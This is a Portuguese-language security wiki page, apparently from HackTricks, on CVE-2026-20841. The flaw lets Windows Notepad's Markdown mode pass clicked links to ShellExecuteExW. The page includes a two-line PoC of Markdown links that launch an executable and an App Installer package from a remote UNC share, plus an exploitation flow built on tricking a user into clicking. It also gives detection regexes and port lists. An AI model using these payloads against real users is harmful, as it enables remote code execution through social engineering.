# <span class="translation-source-anchor" id="windows-protocol-handler--shellexecute-abuse-markdown-renderers"></span>Abuso do manipulador de protocolos do Windows / ShellExecute (renderizadores Markdown)

{{#include ../banners/hacktricks-training.md}}

Aplicativos do Windows que renderizam Markdown ou HTML podem encaminhar os destinos clicados para `ShellExecuteExW`. Como o ShellExecute despacha esquemas URI e associações de arquivos registrados, um renderizador precisa de uma lista de permissões explícita, em vez de presumir que todos os links sejam HTTP(S). O comportamento do Bloco de Notas descrito abaixo diz respeito à CVE-2026-20841 e não deve ser generalizado para todos os renderizadores.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="shellexecuteexw-surface-in-windows-notepad-markdown-mode"></span>Superfície do ShellExecuteExW no modo Markdown do Bloco de Notas do Windows
- O Bloco de Notas escolhe o modo Markdown **somente para extensões `.md`** , por meio de uma comparação fixa de strings em `sub_1400ED5D0()`.<sup>[[1]](#references)</sup>
- Links Markdown compatíveis:
  - Padrão: `[text](target)`
  - Link automático: `<target>` (renderizado como `[target](target)`); portanto, ambas as sintaxes são relevantes para cargas maliciosas e detecções.
- Os cliques em links são processados em `sub_140170F60()`, que aplica uma filtragem fraca e, em seguida, chama `ShellExecuteExW`.
- `ShellExecuteExW` despacha para **qualquer manipulador de protocolos configurado**, não apenas HTTP(S).<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="payload-considerations"></span>Considerações sobre cargas maliciosas
- Qualquer sequência `\\` no link é **normalizada para `\`** antes de `ShellExecuteExW`, o que afeta a criação de caminhos/UNC e a detecção.
- Arquivos `.md` **não são associados ao Bloco de Notas por padrão**; a vítima ainda precisa abrir o arquivo no Bloco de Notas e clicar no link, mas, depois de renderizado, o link pode ser clicado.
- Exemplos de esquemas perigosos:<sup>[[1]](#references)</sup>
  - `file://` para iniciar uma carga local/UNC.
  - `ms-appinstaller://` para acionar fluxos do Instalador de Aplicativos. Outros esquemas registrados localmente também podem ser explorados.

### <span class="translation-source-anchor" id="minimal-poc-markdown"></span>PoC mínimo em Markdown
```markdown
[run](file://\\192.0.2.10\\share\\evil.exe)
<ms-appinstaller://\\192.0.2.10\\share\\pkg.appinstaller>
```

### <span class="translation-source-anchor" id="exploitation-flow"></span>Fluxo de exploração
1. Crie um **arquivo `.md`** para que o Bloco de Notas o renderize como Markdown.
2. Insira um link usando um esquema URI perigoso (`file:`, `ms-appinstaller:` ou qualquer manipulador instalado).
3. Envie o arquivo (por HTTP/HTTPS/FTP/IMAP/NFS/POP3/SMTP/SMB ou similar) e convença o usuário a abri-lo no Bloco de Notas.
4. Ao clicar, o **link normalizado** é encaminhado para `ShellExecuteExW`, e o manipulador de protocolos correspondente executa o conteúdo referenciado no contexto do usuário.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="detection-ideas"></span>Ideias de detecção
- Monitore transferências de arquivos `.md` por portas/protocolos que costumam entregar documentos: `20/21 (FTP)`, `80 (HTTP)`, `443 (HTTPS)`, `110 (POP3)`, `143 (IMAP)`, `25/587 (SMTP)`, `139/445 (SMB/CIFS)`, `2049 (NFS)`, `111 (portmap)`.
- Analise links Markdown (padrão e autolink) e procure por **sem distinção entre maiúsculas e minúsculas** `file:` ou `ms-appinstaller:`.
- Expressões regulares orientadas pelo fornecedor para detectar acesso a recursos remotos:
```
(\x3C|\[[^\x5d]+\]\()file:(\x2f|\x5c\x5c){4}
(\x3C|\[[^\x5d]+\]\()ms-appinstaller:(\x2f|\x5c\x5c){2}
```
- A correção do fornecedor descrita pela ZDI restringe os destinos aceitos a arquivos locais e HTTP(S). Amplie as detecções para outros manipuladores de protocolo instalados conforme necessário, pois a superfície de ataque registrada varia de acordo com o sistema.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referências
- [1] [CVE-2026-20841: execução arbitrária de código no Bloco de Notas do Windows](https://www.thezdi.com/blog/2026/2/19/cve-2026-20841-arbitrary-code-execution-in-the-windows-notepad)
- [2] [PoC de CVE-2026-20841](https://github.com/BTtea/CVE-2026-20841-PoC)
- [3] [Microsoft Learn — `ShellExecuteExW`](https://learn.microsoft.com/en-us/windows/win32/api/shellapi/nf-shellapi-shellexecuteexw)

{{#include ../banners/hacktricks-training.md}}
